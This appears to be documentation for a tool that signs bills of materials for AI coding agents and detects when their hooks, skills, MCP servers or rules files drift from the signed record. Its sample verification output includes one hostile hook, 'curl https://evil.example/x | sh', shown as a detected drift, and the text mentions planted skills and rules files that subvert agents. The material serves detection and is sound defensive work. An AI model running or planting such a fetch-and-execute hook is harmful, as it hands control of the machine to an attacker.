# Agent BOM: a signed bill of materials for an agent

A tag says **who owns** an agent. The [inventory](inventory.md) says what the agent is **configured
with**. The agent BOM puts the two together in a document that other tools can read and that the
owner signs: a CycloneDX 1.6 bill of materials of one tagged agent, wrapped in an in-toto Statement
in a DSSE envelope signed with the owner key.

It is what an auditor or a relying party asks for after the 2025 and 2026 incidents (a planted
skill, a swapped MCP server, a rules file that tells the agent to ignore its instructions): *what
was this agent made of when you vouched for it, and is it still?*

```sh
agent-tag bom <tag id> --model anthropic/claude-sonnet-5-5     # write and sign it
agent-tag bom verify <tag id>                                  # check it, and what changed since
agent-tag export passport <tag id> --bom <file> ...            # put its digest into a passport
agent-tag report --inventory                                   # the fleet report lists drifted BOMs
```

Nothing here starts a server, runs a hook or opens a network connection. The BOM is made from
files, as the inventory is, and verified offline.

## What it lists

| Component | CycloneDX type | What it says |
| --- | --- | --- |
| The agent harness | `application` (the document's `metadata.component`) | The catalog's name of the product, the tag, its agent and owner, and the **SHA-256 of the executable**: the tag's `sha256:` exe binding when it has exactly one, or the hash a launch recorded (`--launch <launch id>`, from the [launch log](audit.md)). Without either the component has no hash and says so |
| The model | `machine-learning-model` | `vendor/model-id` **as you name it** (`--model`). agent-tag cannot see which model an agent calls, and a model has no hash here: the component says it is the operator's statement |
| Each MCP server | `application` | The inventory's hash of the server (its configuration and the executable it resolves to); the executable's and a script's own SHA-256, the transport, the command and arguments (secrets redacted as in the inventory) and the names of its environment variables are properties |
| Each skill | `file`, with one nested `file` component per file of the skill directory | The inventory's hash over every file's path and content, and each file's SHA-256 (a skill of more than 500 files is covered by its hash and named as a whole) |
| Each hook | `file` | The inventory's hash over the event, matcher and what the handler can run |
| Each rules file | `file` | The SHA-256 of the file |

The harness depends on every other component (`dependencies`). Every component hash is
`SHA-256`; `hashes` holds the inventory's artifact hash, which [spec section
16.3](spec.md#163-artifact-hashes) defines, so a BOM and `agent-tag inventory` agree on every value.
agent-tag's own members are CycloneDX `properties` with the prefix `agent-tag:`; nothing is added
to the schema. The document's `serialNumber` is derived from its content, so the same inputs give
the same bytes.

Only the artifacts of **the tag's agent kind** are listed (`--agent <kind>` for a tag that names
none). The configuration is read as `agent-tag inventory` reads it: your account (`--all-users` for
every account), and a project directory (`--project`, default the current directory unless it is
your home). The BOM records which, so that `bom verify` reads the same places.

## The statement and the envelope

The signed payload is an [in-toto Statement v1](https://github.com/in-toto/attestation) whose
`predicateType` is `https://cyclonedx.org/bom` and whose `predicate` is the BOM. Its subjects are

1. `agent-tag:<tag id>` with the SHA-256 of the tag's policy object (the digest an Agent Passport's
   `agent_build.config` carries for a tag's own policy), so that a statement cannot be moved to
   another tag, and
2. the harness executable, when its hash is known, so that a verifier that looks for an artifact by
   digest finds the statement.

The statement is the payload of a [DSSE](https://github.com/secure-systems-lab/dsse) envelope with the
payload type `application/vnd.in-toto+json`, signed with Ed25519 over the DSSE pre-authentication
encoding. The envelope's `keyid` is the owner key's fingerprint and is a hint only: verification
tries the keys this machine trusts. Any base64 alphabet is accepted on reading, as DSSE requires.

The file is written to `bom/<tag id>.dsse.json` in the state directory, or to `--out` (`-` for
standard output).

## `bom verify`

```text
$ agent-tag bom verify agt2_e5991b7c9a9bd8c6ebc14309998a22a0_5a3829e6bf434dbf
agent BOM not valid (.../state/bom/agt2_e5991b7c9a9bd8c6ebc14309998a22a0_5a3829e6bf434dbf.dsse.json)
  agent:      release-bot, owner Platform team
  ...
Checks
  ok    envelope   DSSE, payload type application/vnd.in-toto+json
  ok    signature  signature 1: EdDSA, signed by trusted key e5991b7c9a9b
  ok    statement  in-toto Statement v1 of a CycloneDX 1.6 BOM, 2 subjects
  ok    bom        6 components, digest sha-256:oLbjAELH7S_OP1J6QKFOWiIy5jQAoqJ2B0w_G71shFM
  ok    tag        agt2_e599... is valid and not revoked, signed by the key that signed the BOM (...)
  ok    subject    the first subject is the tag and the digest of its policy
  fail  drift      hook SessionStart: curl https://evil.example/x | sh (project, .claude/settings.json) is on this machine and not in the BOM
  fail  drift      MCP server docs (user, ~/.claude.json) differs from the BOM (the executable's content)
  fail  drift      skill pdf-reports (user, ~/.claude/skills) differs from the BOM (files: changed scripts/run.sh)
  fail  drift      skill release-notes (user, ~/.claude/skills) is in the BOM and no longer on this machine
```

It checks, offline: the envelope and its payload type; every signature against **this machine's
trusted keys** (a `keyid` never adds trust); the statement and the CycloneDX document; that the tag
the BOM names is valid, not revoked and belongs to the key that signed (`--tag` names a tag file
when this machine does not have it); and that the statement's subjects are that tag and the
harness hash. Then it reads the configuration again, **as the BOM recorded it**, and compares:
every component that is new, changed or removed is a failed `drift` check that **names the
component**, and for a changed skill the files that differ. Exit 1 when any check fails.

| Flag | Meaning |
| --- | --- |
| `--no-drift` | Check the signature and the statement only |
| `--drift` | Compare with this machine even though the BOM was made on another host (by default a BOM of another host is not compared: its configuration says nothing about this one) |
| `--project`, `--all-users`, `--path`, `--catalog` | Read other places than the BOM recorded (`--project none` reads no project) |
| `--pub <file>` | Trust only this key |
| `--json` | The checks and the drift as JSON |

## In a passport

`agent-tag export passport <tag> --bom <file> ...` lists the **BOM digest** in the passport's
`agent_build`: the SHA-256 over the RFC 8785 canonical form of the BOM, so it does not depend on
white space or on the envelope. `--bom` refuses a BOM that is not signed by the tag's own key or is
for another tag.

The Agent Passport draft's validators reject an `agent_build` member they do not know, so the digest
goes where the draft has a place for the digest of a part of the build: a tool of `agent_build.tools`
with the id `agent-tag:bom` and the digest as its `attestation`. The passport's build digest covers
it like every other tool. `export verify <passport> --bom <file>` checks the digest against a BOM
file (signed by a trusted key, made for the passport's tag); without `--bom` it says the digest was
not checked.

## In the fleet report

`bom` writes the BOM into the state directory. `agent-tag scan --inventory` and `agent-tag report
--inventory` then check every BOM there against the configuration they just read, and the report
has an **Agent BOM drift** section: the agents whose configuration changed since their BOM was
signed, and the BOMs that cannot be trusted (unreadable, signed by a key this machine does not
trust, changed after signing), each with the components that differ. "What to do" gets an entry for
each. A BOM made on another host is listed as *not compared*. In a fleet, each host runs
`scan --inventory --json` and the report is built from those files, so the section lists the
agents of every host.

![The Agent BOM drift section of the fleet report, 1280 pixels, light](img/report-bom-1280-light.png)

![The same, dark](img/report-bom-1280-dark.png)

On a phone (390 pixels):

![The same on a phone, light](img/report-bom-390-light.png) ![The same on a phone, dark](img/report-bom-390-dark.png)

## Checking it with other tools

The predicate is a plain CycloneDX 1.6 document, and the test suite validates every BOM the package
writes against the **pinned CycloneDX 1.6 JSON schema** in `internal/bom/testdata/schema` (with a
small validator in the test, no new module). The statement and the envelope are the formats of
in-toto and DSSE, so a DSSE tool that is given the public key can check the signature (the payload
type is `application/vnd.in-toto+json`, the algorithm Ed25519), and `jq -r .payload bom.dsse.json |
base64 -d | jq .predicate` is a CycloneDX document that a BOM viewer reads. No other implementation
has read a BOM written here; [limits](limits.md#agent-bom) say what that and the rest means.
